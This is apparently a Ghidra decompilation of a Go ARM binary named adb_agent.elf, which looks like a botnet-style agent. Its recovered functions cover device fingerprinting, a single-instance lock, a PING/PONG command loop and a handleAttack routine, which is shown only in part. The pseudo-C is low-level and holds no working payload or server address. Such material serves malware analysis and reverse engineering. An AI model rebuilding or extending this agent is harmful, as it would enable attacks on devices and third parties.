/*
 * Decompilato con Ghidra 11.4.3
 * Programma: adb_agent.elf
 * Architettura: ARM:LE:32:v8
 * Nomi ricostruiti dalla pclntab Go (lo script gopcln.py)
 */

// ---- main.init @ 0026c428 ----

void main_init(void)

{
  undefined *extraout_r1;
  undefined *extraout_r1_00;
  undefined *puVar1;
  undefined4 *unaff_r8;
  int unaff_r10;
  code *UNRECOVERED_JUMPTABLE;
  undefined *puStack_8;
  int iStack_4;
  
  while (puVar1 = PTR_DAT_0026c4f0, &stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    UNRECOVERED_JUMPTABLE = (code *)0x26c4e8;
    FUN_00086d30();
  }
  FUN_001341c4();
  if (iStack_4 == 0) {
    iStack_4 = 0x14;
    puStack_8 = PTR_DAT_0026c4f4;
  }
  *(int *)PTR_DAT_0026c4f8 = iStack_4;
  if (*(int *)PTR_DAT_0026c4fc != 0) {
    FUN_00088800();
    *unaff_r8 = extraout_r1;
    unaff_r8[1] = *(undefined4 *)PTR_DAT_0026c500;
    puStack_8 = extraout_r1;
  }
  *(undefined **)PTR_DAT_0026c500 = puStack_8;
  func_0x0026c72c();
  *(undefined4 *)PTR_DAT_0026c504 = 7;
  if (*(int *)PTR_DAT_0026c4fc != 0) {
    FUN_00088800();
    *unaff_r8 = extraout_r1_00;
    unaff_r8[1] = *(undefined4 *)PTR_DAT_0026c508;
    puVar1 = extraout_r1_00;
  }
  *(undefined **)PTR_DAT_0026c508 = puVar1;
                    /* WARNING: Could not recover jumptable at 0x0026c4dc. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (*UNRECOVERED_JUMPTABLE)();
  return;
}


// ---- main.memTotalMB @ 0026c50c ----

/* WARNING: Removing unreachable block (ram,0x0026c638) */
/* WARNING: Removing unreachable block (ram,0x0026c66c) */

void FUN_0026c50c(void)

{
  int iVar1;
  int unaff_r10;
  undefined4 in_stack_00000004;
  int local_24;
  int local_20;
  int local_1c;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086d30();
  }
  FUN_00135264();
  if (local_24 == 0) {
    FUN_0006f7b4();
    FUN_0009c90c();
    for (iVar1 = 0; iVar1 < local_1c; iVar1 = iVar1 + 1) {
      if (8 < *(int *)(local_20 + iVar1 * 8 + 4)) {
        FUN_00013560();
        FUN_0009cb80();
      }
    }
    return;
  }
  return;
}


// ---- main.computeThreads @ 0026c6ac ----

void FUN_0026c6ac(void)

{
  int unaff_r10;
  undefined4 in_stack_00000004;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086d30();
  }
  FUN_0026c50c();
  if (local_4 < 0x1001) {
    return;
  }
  if (local_4 < 0x1801) {
    return;
  }
  if (0x2000 < local_4) {
    if (local_4 < 0x3001) {
      return;
    }
    return;
  }
  return;
}


// ---- main.getDeviceID @ 0026c72c ----

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void main_getDeviceID(undefined4 param_1)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  char cVar10;
  int unaff_r10;
  undefined1 *puVar11;
  undefined4 unaff_lr;
  undefined1 uVar12;
  
code_r0x0026c72c:
  if (*(undefined1 **)(unaff_r10 + 8) < register0x00000054) {
    puVar11 = (undefined1 *)((int)register0x00000054 + -0x6c);
    *(undefined4 *)((int)register0x00000054 + -0x6c) = unaff_lr;
    *(undefined **)((int)register0x00000054 + -0x68) =
         PTR_s_DEVICE_IDtlsrsakex_s__x__x_Hands_0026cab8;
    *(undefined4 *)((int)register0x00000054 + -100) = 9;
    FUN_001341c4();
    if (*(int *)((int)register0x00000054 + -0x5c) != 0) {
      *(undefined4 *)((int)register0x00000054 + 4) =
           *(undefined4 *)((int)register0x00000054 + -0x60);
      *(int *)((int)register0x00000054 + 8) = *(int *)((int)register0x00000054 + -0x5c);
                    /* WARNING: Could not recover jumptable at 0x0026c868. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (**(code **)((int)register0x00000054 + -0x6c))();
      return;
    }
    *(undefined **)((int)register0x00000054 + -0x68) =
         PTR_s__proc_sys_kernel_random_boot_id__0026cabc;
    *(undefined4 *)((int)register0x00000054 + -100) = 0x1f;
    FUN_00135264();
    if (*(int *)((int)register0x00000054 + -0x54) != 0) {
LAB_0026c7d4:
      *(undefined **)((int)register0x00000054 + -0x68) = PTR_DAT_0026cac0;
      *(undefined4 *)((int)register0x00000054 + -100) = 0x12;
      FUN_00135264();
      if (*(int *)((int)register0x00000054 + -0x54) != 0) {
LAB_0026c86c:
        FUN_00136e50();
        if ((*(int *)((int)register0x00000054 + -0x60) == 0) &&
           (*(int *)((int)register0x00000054 + -100) != 0)) {
          *(undefined4 *)((int)register0x00000054 + 4) =
               *(undefined4 *)((int)register0x00000054 + -0x68);
          *(int *)((int)register0x00000054 + 8) = *(int *)((int)register0x00000054 + -100);
                    /* WARNING: Could not recover jumptable at 0x0026c97c. Too many branches */
                    /* WARNING: Treating indirect jump as call */
          (**(code **)((int)register0x00000054 + -0x6c))();
          return;
        }
        uVar2 = FUN_001254c0();
        uVar2 = FUN_00088f7c(uVar2,(undefined1 *)((int)register0x00000054 + -0x68),
                             (undefined1 *)((int)register0x00000054 + -0x14));
        FUN_00088f7c(uVar2,(undefined1 *)((int)register0x00000054 + -0x14),
                     (undefined1 *)((int)register0x00000054 + -0x34));
        uVar5 = *(uint *)((int)register0x00000054 + -0x34);
        if ((*(uint *)((int)register0x00000054 + -0x30) & 0x80000000) == 0) {
          uVar8 = *(uint *)((int)register0x00000054 + -0x2c);
          iVar3 = *(int *)((int)register0x00000054 + -0x28);
        }
        else {
          uVar1 = *(uint *)((int)register0x00000054 + -0x30) << 1;
          uVar7 = (uVar5 << 1) >> 0x1f | (uVar5 >> 0x1f | uVar1) << 1;
          uVar8 = uVar7 + _UNK_0026cac8;
          iVar3 = (0xd - ((int)uVar1 >> 0x1f)) + (uint)CARRY4(uVar7,_UNK_0026cac8);
        }
        *(undefined4 *)((int)register0x00000054 + -0x1c) = 0;
        *(undefined4 *)((int)register0x00000054 + -0x18) = 0;
        *(ulonglong *)((int)register0x00000054 + -0x68) =
             (ulonglong)_UNK_0026cacc * (ulonglong)uVar8 +
             (CONCAT44(iVar3 * _UNK_0026cacc,uVar5) & 0xffffffff3fffffff) +
             CONCAT44(_UNK_0026cad4,_UNK_0026cad0);
        FUN_0001b838();
        *(undefined4 *)((int)register0x00000054 + -0x1c) = _UNK_0026cad8;
        *(undefined4 *)((int)register0x00000054 + -0x18) =
             *(undefined4 *)((int)register0x00000054 + -0x60);
        *(undefined4 *)((int)register0x00000054 + -0x68) = _UNK_0026cadc;
        *(undefined4 *)((int)register0x00000054 + -100) = 6;
        *(undefined1 **)((int)register0x00000054 + -0x60) =
             (undefined1 *)((int)register0x00000054 + -0x1c);
        *(undefined4 *)((int)register0x00000054 + -0x5c) = 1;
        *(undefined4 *)((int)register0x00000054 + -0x58) = 1;
        FUN_0013c924();
        *(undefined4 *)((int)register0x00000054 + 4) =
             *(undefined4 *)((int)register0x00000054 + -0x54);
        *(undefined4 *)((int)register0x00000054 + 8) =
             *(undefined4 *)((int)register0x00000054 + -0x50);
                    /* WARNING: Could not recover jumptable at 0x0026c96c. Too many branches */
                    /* WARNING: Treating indirect jump as call */
        (**(code **)((int)register0x00000054 + -0x6c))();
        return;
      }
      *(undefined4 *)((int)register0x00000054 + -0x68) = 0;
      *(undefined4 *)((int)register0x00000054 + -100) =
           *(undefined4 *)((int)register0x00000054 + -0x60);
      *(undefined4 *)((int)register0x00000054 + -0x60) =
           *(undefined4 *)((int)register0x00000054 + -0x5c);
      FUN_0006f7b4();
      *(undefined4 *)((int)register0x00000054 + -0x68) =
           *(undefined4 *)((int)register0x00000054 + -0x5c);
      *(undefined4 *)((int)register0x00000054 + -100) =
           *(undefined4 *)((int)register0x00000054 + -0x58);
      *(undefined **)((int)register0x00000054 + -0x60) = PTR_DAT_0026cac4;
      *(undefined4 *)((int)register0x00000054 + -0x5c) = 1;
      *(undefined4 *)((int)register0x00000054 + -0x58) = 0;
      *(undefined4 *)((int)register0x00000054 + -0x54) = 0xffffffff;
      FUN_0009c90c();
      iVar3 = *(int *)((int)register0x00000054 + -0x50);
      *(int *)((int)register0x00000054 + -0x38) = iVar3;
      iVar4 = *(int *)((int)register0x00000054 + -0x4c);
      *(int *)((int)register0x00000054 + -0x44) = iVar4;
      iVar6 = 0;
      do {
        if (iVar4 <= iVar6) goto LAB_0026c86c;
        *(int *)((int)register0x00000054 + -0x3c) = iVar6;
        uVar5 = *(uint *)(iVar3 + iVar6 * 8 + 4);
        *(uint *)((int)register0x00000054 + -0x40) = uVar5;
        iVar9 = *(int *)(iVar3 + iVar6 * 8);
        *(int *)((int)register0x00000054 + -0x20) = iVar9;
        if ((int)uVar5 < 0xc) {
          cVar10 = '\0';
        }
        else {
          *(int *)((int)register0x00000054 + -0x68) = iVar9;
          *(undefined4 *)((int)register0x00000054 + -100) = _UNK_0026cae0;
          *(undefined4 *)((int)register0x00000054 + -0x60) = 0xc;
          FUN_00013560();
          cVar10 = *(char *)((int)register0x00000054 + -0x5c);
          iVar4 = *(int *)((int)register0x00000054 + -0x44);
          iVar6 = *(int *)((int)register0x00000054 + -0x3c);
          uVar5 = *(uint *)((int)register0x00000054 + -0x40);
          iVar9 = *(int *)((int)register0x00000054 + -0x20);
          iVar3 = *(int *)((int)register0x00000054 + -0x38);
        }
        if (cVar10 != '\0') {
          if ((int)uVar5 < 0xc) {
            cVar10 = '\0';
          }
          else {
            *(int *)((int)register0x00000054 + -0x68) = iVar9;
            *(undefined4 *)((int)register0x00000054 + -100) = _UNK_0026cae0;
            *(undefined4 *)((int)register0x00000054 + -0x60) = 0xc;
            FUN_00013560();
            cVar10 = *(char *)((int)register0x00000054 + -0x5c);
            iVar4 = *(int *)((int)register0x00000054 + -0x44);
            iVar6 = *(int *)((int)register0x00000054 + -0x3c);
            uVar5 = *(uint *)((int)register0x00000054 + -0x40);
            iVar9 = *(int *)((int)register0x00000054 + -0x20);
            iVar3 = *(int *)((int)register0x00000054 + -0x38);
          }
          if (cVar10 != '\0') {
            uVar12 = uVar5 == 0xc;
            if (uVar5 < 0xc) goto LAB_0026ca90;
            iVar9 = iVar9 + ((int)(0xc - uVar5) >> 0x1f & 0xcU);
            uVar5 = uVar5 - 0xc;
          }
          *(int *)((int)register0x00000054 + -0x68) = iVar9;
          *(uint *)((int)register0x00000054 + -100) = uVar5;
          FUN_0009e7c4(iVar3,iVar4);
          if (*(int *)((int)register0x00000054 + -0x5c) != 0) {
            *(undefined4 *)((int)register0x00000054 + 4) =
                 *(undefined4 *)((int)register0x00000054 + -0x60);
            *(int *)((int)register0x00000054 + 8) = *(int *)((int)register0x00000054 + -0x5c);
                    /* WARNING: Could not recover jumptable at 0x0026ca8c. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((int)register0x00000054 + -0x6c))();
            return;
          }
          iVar3 = *(int *)((int)register0x00000054 + -0x38);
          iVar4 = *(int *)((int)register0x00000054 + -0x44);
          iVar6 = *(int *)((int)register0x00000054 + -0x3c);
        }
        iVar6 = iVar6 + 1;
      } while( true );
    }
    *(undefined4 *)((int)register0x00000054 + -0x68) = 0;
    *(undefined4 *)((int)register0x00000054 + -100) =
         *(undefined4 *)((int)register0x00000054 + -0x60);
    *(undefined4 *)((int)register0x00000054 + -0x60) =
         *(undefined4 *)((int)register0x00000054 + -0x5c);
    FUN_0006f7b4();
    *(undefined4 *)((int)register0x00000054 + -0x68) =
         *(undefined4 *)((int)register0x00000054 + -0x5c);
    *(undefined4 *)((int)register0x00000054 + -100) =
         *(undefined4 *)((int)register0x00000054 + -0x58);
    uVar2 = FUN_0009e7c4();
    uVar5 = *(uint *)((int)register0x00000054 + -0x5c);
    if ((int)uVar5 < 8) goto LAB_0026c7d4;
    uVar12 = uVar5 == 0x14;
    if (0x13 < uVar5) {
      *(undefined4 *)((int)register0x00000054 + 4) =
           *(undefined4 *)((int)register0x00000054 + -0x60);
      *(undefined4 *)((int)register0x00000054 + 8) = 0x14;
                    /* WARNING: Could not recover jumptable at 0x0026c7d0. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (**(code **)((int)register0x00000054 + -0x6c))();
      return;
    }
    goto LAB_0026ca9c;
  }
  goto LAB_0026caa8;
LAB_0026ca90:
  uVar2 = FUN_000888d0(0xc,uVar5,iVar6);
LAB_0026ca9c:
  param_1 = FUN_00088890(uVar2,0x14);
  register0x00000054 = (BADSPACEBASE *)((int)register0x00000054 + -0x6c);
  if ((bool)uVar12) {
    register0x00000054 = (BADSPACEBASE *)puVar11;
  }
LAB_0026caa8:
  unaff_lr = 0x26cab0;
  param_1 = FUN_00086d30(param_1);
  goto code_r0x0026c72c;
}


// ---- main.lockInstance @ 0026cae4 ----

void FUN_0026cae4(void)

{
  int iVar1;
  int unaff_r10;
  undefined4 in_stack_00000004;
  int *local_30;
  int local_2c;
  undefined *local_10;
  undefined4 local_c;
  undefined *local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086d30();
  }
  FUN_00088b90(0,&local_10);
  local_c = 0x1f;
  local_10 = PTR_s__data_local_tmp__adb_agent_lockb_0026cc4c;
  local_4 = 0x14;
  local_8 = PTR_DAT_0026cc50;
  iVar1 = 0;
  while( true ) {
    if (1 < iVar1) {
      return;
    }
    FUN_00134dec();
    if (local_2c == 0) break;
    iVar1 = iVar1 + 1;
  }
  if ((local_30 != (int *)0x0) && (*(char *)(*local_30 + 0x34) != '\0')) {
    FUN_0013045c();
  }
  FUN_001188d4();
  FUN_0013cc24();
  FUN_00136400();
  return;
}


// ---- main.main @ 0026cc64 ----

void FUN_0026cc64(void)

{
  undefined4 uVar1;
  undefined *puVar2;
  int unaff_r10;
  undefined *local_94;
  undefined *local_90;
  undefined *local_8c;
  undefined4 local_88;
  undefined **local_84;
  undefined1 *local_80;
  int local_7c;
  undefined1 local_69;
  undefined *local_68;
  undefined *local_64;
  undefined1 *local_60;
  undefined *local_5c;
  undefined *local_58;
  undefined1 *local_54;
  undefined1 auStack_50 [20];
  undefined *local_3c;
  undefined *local_38;
  undefined *local_34;
  undefined *local_30;
  undefined *local_2c;
  undefined4 local_28;
  undefined *local_24;
  undefined4 local_20;
  undefined *local_1c;
  undefined4 local_18;
  undefined *local_14;
  undefined4 local_10;
  undefined *local_c;
  undefined *local_8;
  undefined **local_4;
  
  while (&local_18 <= *(undefined4 **)(unaff_r10 + 8)) {
    FUN_00086d30();
  }
  local_4 = (undefined **)0x0;
  local_69 = 0;
  FUN_0026cae4();
  if (local_94 != (undefined *)0x0) {
    local_c = PTR_LAB_0026cfb4;
    local_8 = local_94;
    local_4 = &local_c;
    local_69 = 1;
  }
  FUN_0026c6ac();
  local_68 = local_94;
  FUN_0026c50c();
  local_64 = local_94;
  FUN_00088b80(0,&local_2c);
  local_94 = *(undefined **)PTR_DAT_0026cfb8;
  local_90 = *(undefined **)PTR_DAT_0026cfbc;
  FUN_0001b8f4();
  local_2c = PTR_DAT_0026cfc0;
  local_28 = local_8c;
  local_94 = *(undefined **)PTR_DAT_0026cfc4;
  local_90 = *(undefined **)PTR_DAT_0026cfc8;
  FUN_0001b8f4();
  local_24 = PTR_DAT_0026cfc0;
  local_20 = local_8c;
  local_94 = local_64;
  FUN_0001b7c4();
  local_1c = PTR_DAT_0026cfcc;
  local_18 = local_90;
  local_94 = local_68;
  FUN_0001b7c4();
  local_14 = PTR_DAT_0026cfcc;
  local_10 = local_90;
  local_90 = *(undefined **)PTR_DAT_0026cfd0;
  local_94 = PTR_DAT_0026cfd4;
  local_8c = PTR_DAT_0026cfd8;
  local_88 = 0x2a;
  local_84 = &local_2c;
  local_80 = &DAT_00000004;
  local_7c = 4;
  FUN_0013c860();
  local_5c = (undefined *)0x0;
  local_60 = DAT_0026cfdc;
  do {
    uVar1 = FUN_001254c0();
    FUN_00088f7c(uVar1,&local_94,auStack_50);
    local_94 = local_68;
    FUN_0026d050();
    puVar2 = local_90;
    if (local_90 != (undefined *)0x0) {
      if (local_90 != (undefined *)0x0) {
        local_90 = *(undefined **)(local_90 + 4);
      }
      local_30 = local_8c;
      local_94 = PTR_DAT_0026cfd4;
      local_8c = DAT_0026cfe0;
      local_88 = 0x13;
      local_84 = &local_34;
      local_80 = (undefined1 *)0x1;
      local_7c = 1;
      local_34 = local_90;
      local_90 = *(undefined **)PTR_DAT_0026cfd0;
      puVar2 = (undefined *)FUN_0013c860();
    }
    FUN_00088f7c(puVar2,auStack_50,&local_94);
    FUN_00124d2c();
    local_94 = local_60;
    if (DAT_0026cfe4 < local_80 && local_7c == 6 || 6 < local_7c) {
      local_5c = (undefined *)0x0;
      local_94 = DAT_0026cfdc;
    }
    local_3c = (undefined *)0x0;
    local_38 = (undefined *)0x0;
    local_90 = local_5c;
    local_60 = local_94;
    FUN_0001b838();
    local_3c = DAT_0026cfe8;
    local_38 = local_8c;
    local_54 = (undefined1 *)((int)local_60 << 1);
    local_58 = (undefined *)((uint)local_60 >> 0x1f | (int)local_5c << 1);
    local_90 = *(undefined **)PTR_DAT_0026cfd0;
    local_94 = PTR_DAT_0026cfd4;
    local_8c = DAT_0026cfec;
    local_88 = 0x14;
    local_84 = &local_3c;
    local_80 = (undefined1 *)0x1;
    local_7c = 1;
    FUN_0013c860();
    local_94 = local_60;
    local_90 = local_5c;
    FUN_00086700();
    local_5c = local_58;
    local_60 = local_54;
    if (DAT_0026cfe4 < local_54 && local_58 == (undefined *)0x6 || 6 < (int)local_58) {
      local_5c = (undefined *)0x6;
      local_60 = DAT_0026cfe4;
    }
  } while( true );
}


// ---- main.main.deferwrap1 @ 0026cff0 ----

void main_main_deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 auStack_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)auStack_c;
  }
  if (*(undefined4 **)(unaff_r7 + 4) != (undefined4 *)0x0) {
    auStack_c[0] = **(undefined4 **)(unaff_r7 + 4);
    FUN_00135cf0();
  }
  return;
}


// ---- main.runOnce @ 0026d050 ----

void FUN_0026d050(void)

{
  undefined4 uVar1;
  char *pcVar2;
  char *pcVar3;
  char *pcVar4;
  undefined1 *extraout_r3;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 in_stack_00000004;
  char *local_b8;
  char *local_b4;
  char *local_b0;
  undefined1 *local_ac;
  char *local_a8;
  undefined1 *local_a4;
  int local_a0;
  char *local_9c;
  int local_98;
  undefined1 local_8d;
  char acStack_8c [32];
  char acStack_6c [8];
  char *local_64;
  int local_60;
  char *local_5c;
  char *local_58;
  char *local_54;
  undefined1 auStack_50 [20];
  char *local_3c;
  char *local_38;
  undefined4 local_34 [2];
  char *local_2c;
  char **local_28;
  undefined *local_24;
  char *local_20;
  undefined4 local_1c;
  int local_18;
  char *local_14;
  char *local_10;
  char *local_c;
  undefined4 *local_8;
  undefined **local_4;
  
  while (&local_3c <= *(char ***)(unaff_r10 + 8)) {
    FUN_00086d30();
  }
  local_8 = (undefined4 *)0x0;
  local_4 = (undefined **)0x0;
  local_8d = 0;
  local_b0 = (char *)*DAT_0026d610;
  local_ac = (undefined1 *)*DAT_0026d614;
  local_b8 = DAT_0026d618;
  local_b4 = (char *)0x3;
  local_a8 = DAT_0026d61c;
  local_a4 = (undefined1 *)0x2;
  FUN_001947f4();
  if (local_98 == 0) {
    local_60 = local_a0;
    local_3c = local_9c;
    local_1c = DAT_0026d620;
    local_18 = local_a0;
    local_14 = local_9c;
    local_8 = &local_1c;
    local_8d = 1;
    local_ac = (undefined1 *)*DAT_0026d624;
    local_a8 = (char *)*DAT_0026d628;
    local_b8 = acStack_8c;
    local_b4 = (char *)DAT_0026d62c;
    local_b0 = (char *)0x6;
    local_a4 = PTR_DAT_0026d630;
    local_a0 = 1;
    FUN_0006f5e0();
    local_b8 = (char *)0x0;
    local_b4 = local_9c;
    local_b0 = (char *)local_98;
    FUN_0006f9f4();
    local_b8 = local_3c;
    local_b4 = local_ac;
    local_b0 = local_a8;
    local_ac = local_a4;
    (**(code **)(local_60 + 0x2c))();
    if (local_a4 != (undefined1 *)0x0) {
      local_8d = 0;
      (*(code *)*local_8)();
      return;
    }
    local_b8 = PTR_DAT_0026d634;
    local_b4 = &DAT_00000010;
    FUN_00015b2c();
    local_58 = local_b0;
    local_b8 = PTR_DAT_0026d638;
    FUN_0001e500();
    *(undefined **)local_b4 = PTR_LAB_0026d63c;
    *(int *)(local_b4 + 4) = local_60;
    pcVar2 = local_b4;
    if (*(int *)PTR_DAT_0026d640 != 0) {
      pcVar2 = (char *)FUN_00088800();
      *unaff_r8 = local_3c;
      unaff_r8[1] = local_58;
    }
    *(char **)(pcVar2 + 8) = local_3c;
    *(char **)(pcVar2 + 0xc) = local_58;
    local_b8 = pcVar2;
    FUN_0005ca98();
    local_b8 = DAT_0026d61c;
    local_b4 = (char *)0x2;
    FUN_001232b8();
    local_5c = local_b0;
    local_24 = PTR_FUN_0026d644;
    local_20 = local_b0;
    local_4 = &local_24;
    local_8d = 3;
    uVar1 = FUN_001254c0();
    FUN_00088f7c(uVar1,&local_b8,auStack_50);
    do {
      while( true ) {
        local_10 = (char *)0x0;
        local_c = (char *)0x0;
        uVar1 = *(undefined4 *)local_5c;
        FUN_00088b90(0,local_34);
        local_2c = local_58;
        local_28 = &local_10;
        local_b8 = (char *)local_34;
        local_b4 = acStack_6c;
        local_b0 = (char *)0x0;
        local_a8 = (char *)0x2;
        local_a4 = (undefined1 *)CONCAT31(local_a4._1_3_,1);
        local_ac = extraout_r3;
        local_34[0] = uVar1;
        uVar1 = FUN_00065a80();
        if (local_a0 == 0) break;
        if ((char)local_9c == '\0') {
          local_b8 = PTR_DAT_0026d664;
          local_b4 = (char *)0x3;
          local_b0 = (char *)0x0;
          local_ac = (undefined1 *)0x0;
          local_a8 = (char *)0x0;
          FUN_00139910();
          local_8d = 1;
          (*(code *)*local_4)();
          local_8d = 0;
          (*(code *)*local_8)();
          return;
        }
        local_64 = local_c;
        local_54 = local_10;
        uVar1 = FUN_001254c0();
        FUN_00088f7c(uVar1,&local_b8,auStack_50);
        if (((((local_64 != &DAT_00000004) || (*local_54 != 'P')) || (local_54[1] != 'O')) ||
            ((local_54[2] != 'N' || (local_54[3] != 'G')))) && (local_64 != (char *)0x0)) {
          local_b8 = local_54;
          local_b4 = local_64;
          FUN_0009d9a8();
          if (6 < (int)local_ac) {
            local_b8 = local_b0;
            local_b4 = PTR_DAT_0026d648;
            local_b0 = &DAT_00000007;
            FUN_00013560();
            if ((char)local_ac != '\0') {
              local_b8 = PTR_DAT_0026d64c;
              FUN_0001e500();
              *(undefined **)local_b4 = PTR_LAB_0026d650;
              *(char **)(local_b4 + 8) = local_64;
              pcVar2 = local_b4;
              if (*(int *)PTR_DAT_0026d640 != 0) {
                pcVar2 = (char *)FUN_000887f0();
                pcRam00000001 = local_54;
              }
              *(char **)(pcVar2 + 4) = local_54;
              *(undefined4 *)(pcVar2 + 0xc) = in_stack_00000004;
              local_b8 = pcVar2;
              FUN_0005ca98();
            }
          }
        }
      }
      FUN_00088f7c(uVar1,auStack_50,&local_b8);
      FUN_00124d2c();
      if (8 < local_a0 || local_a0 == 8 && DAT_0026d654 < local_a4) {
        local_b8 = PTR_DAT_0026d668;
        local_b4 = (char *)0x11;
        local_b0 = (char *)0x0;
        local_ac = (undefined1 *)0x0;
        local_a8 = (char *)0x0;
        FUN_00139910();
        local_8d = 1;
        (*(code *)*local_4)();
        local_8d = 0;
        (*(code *)*local_8)();
        return;
      }
      local_b8 = PTR_DAT_0026d658;
      FUN_0001e500();
      local_38 = local_b4;
      pcVar2 = PTR_s_PING__s__dtls__Earlyfalse<nil>_n_0026d65c;
      pcVar4 = local_b4;
      do {
        pcVar3 = pcVar2 + 1;
        *pcVar4 = *pcVar2;
        pcVar2 = pcVar3;
        pcVar4 = pcVar4 + 1;
      } while ((int)pcVar3 <= (int)PTR_s__s__dtls__Earlyfalse<nil>_nil_Er_0026d660);
      local_b8 = local_3c;
      local_b0 = &DAT_00000005;
      local_ac = &DAT_00000005;
      (**(code **)(local_60 + 0x2c))();
    } while (local_a4 == (undefined1 *)0x0);
    local_8d = 1;
    (*(code *)*local_4)();
    local_8d = 0;
    (*(code *)*local_8)();
    return;
  }
  return;
}


// ---- main.runOnce.gowrap3 @ 0026d66c ----

void main_runOnce_gowrap3(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&uStack_c;
  }
  uStack_c = *(undefined4 *)(unaff_r7 + 4);
  uStack_8 = *(undefined4 *)(unaff_r7 + 8);
  uStack_4 = *(undefined4 *)(unaff_r7 + 0xc);
  FUN_0026d90c();
  return;
}


// ---- main.runOnce.deferwrap2 @ 0026d6d0 ----

void FUN_0026d6d0(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  int local_8 [2];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_8;
  }
  local_8[0] = *(int *)(unaff_r7 + 4) + 4;
  FUN_000868b0();
  return;
}


// ---- main.runOnce.func1 @ 0026d72c ----

void main_runOnce_func1(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int unaff_r7;
  int unaff_r10;
  undefined4 unaff_lr;
  int iStack_80;
  undefined4 uStack_7c;
  int iStack_78;
  undefined1 auStack_60 [4];
  undefined4 uStack_5c;
  undefined4 uStack_58;
  int iStack_54;
  int iStack_50;
  undefined4 uStack_3c;
  undefined4 uStack_38;
  undefined1 auStack_34 [40];
  undefined1 auStack_c [4];
  int iStack_8;
  
  while (auStack_c <= *(undefined1 **)(unaff_r10 + 8)) {
    unaff_lr = 0x26d89c;
    FUN_00086ccc();
  }
  iVar4 = *(int *)(unaff_r7 + 8);
  iVar3 = *(int *)(unaff_r7 + 4);
  if (*(int *)(unaff_r7 + 4) != 0) {
    FUN_0001ba3c();
    iVar3 = iStack_80;
  }
  if (iVar3 == DAT_0026d8a8) {
    iVar1 = iVar4;
    if (0xfff < *(int *)(iVar4 + 4)) goto LAB_0026d868;
  }
  else {
    iVar1 = 0;
  }
  FUN_00088b74(0,auStack_34,iVar3,iVar1,unaff_lr);
  iStack_80 = 0x1000;
  FUN_0006b348();
  uVar2 = FUN_00088b74(0,auStack_60,uStack_7c);
  uStack_5c = 0x1000;
  uStack_58 = 0x1000;
  uStack_3c = 0xffffffff;
  uStack_38 = 0xffffffff;
  iStack_54 = iVar3;
  iStack_50 = iVar4;
  FUN_00088f4c(uVar2,auStack_60,auStack_34);
LAB_0026d868:
  while (FUN_000a0d5c(), iStack_78 == 0) {
    FUN_0009e7c4();
    iStack_8 = iStack_80;
    FUN_00015d90();
  }
  FUN_000166cc();
  return;
}


// ---- main.runOnce.deferwrap1 @ 0026d8b0 ----

void FUN_0026d8b0(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 8);
  (**(code **)(*(int *)(unaff_r7 + 4) + 0x10))();
  return;
}


// ---- main.handleAttack @ 0026d90c ----

void FUN_0026d90c(void)

{
  undefined4 uVar1;
  int unaff_r10;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 in_stack_0000000c;
  undefined4 local_80;
  undefined4 local_7c;
  char *local_78;
  int local_74;
  undefined4 local_6c;
  int local_68;
  undefined4 local_64 [5];
  undefined1 local_4d;
  undefined4 local_4c;
  int local_48;
  char *local_44;
  undefined4 local_40;
  char *local_3c;
  char *local_38;
  undefined1 auStack_34 [20];
  undefined4 local_20;
  undefined4 local_1c;
  undefined1 auStack_18 [20];
  undefined4 *local_4;
  
  while( true ) {
    if (*(undefined4 ***)(unaff_r10 + 8) < &local_4) break;
    FUN_00086d30();
  }
  local_4 = (undefined4 *)0x0;
  local_4d = 0;
  local_80 = in_stack_00000004;
  local_7c = in_stack_00000008;
  FUN_0009cb80();
  if (3 < local_74) {
    local_3c = local_78;
    local_80 = DAT_0026db98;
    local_7c = 0;
    local_78 = (char *)0x1;
    thunk_FUN_00013180();
    if ((char)local_74 != '\0') {
      local_20 = DAT_0026db9c;
      local_1c = DAT_0026db98;
      local_4 = &local_20;
      local_4d = 1;
      local_80 = *(undefined4 *)(local_3c + 8);
      local_7c = *(undefined4 *)(local_3c + 0xc);
      FUN_0009d9a8();
      local_80 = *(undefined4 *)(local_3c + 0x18);
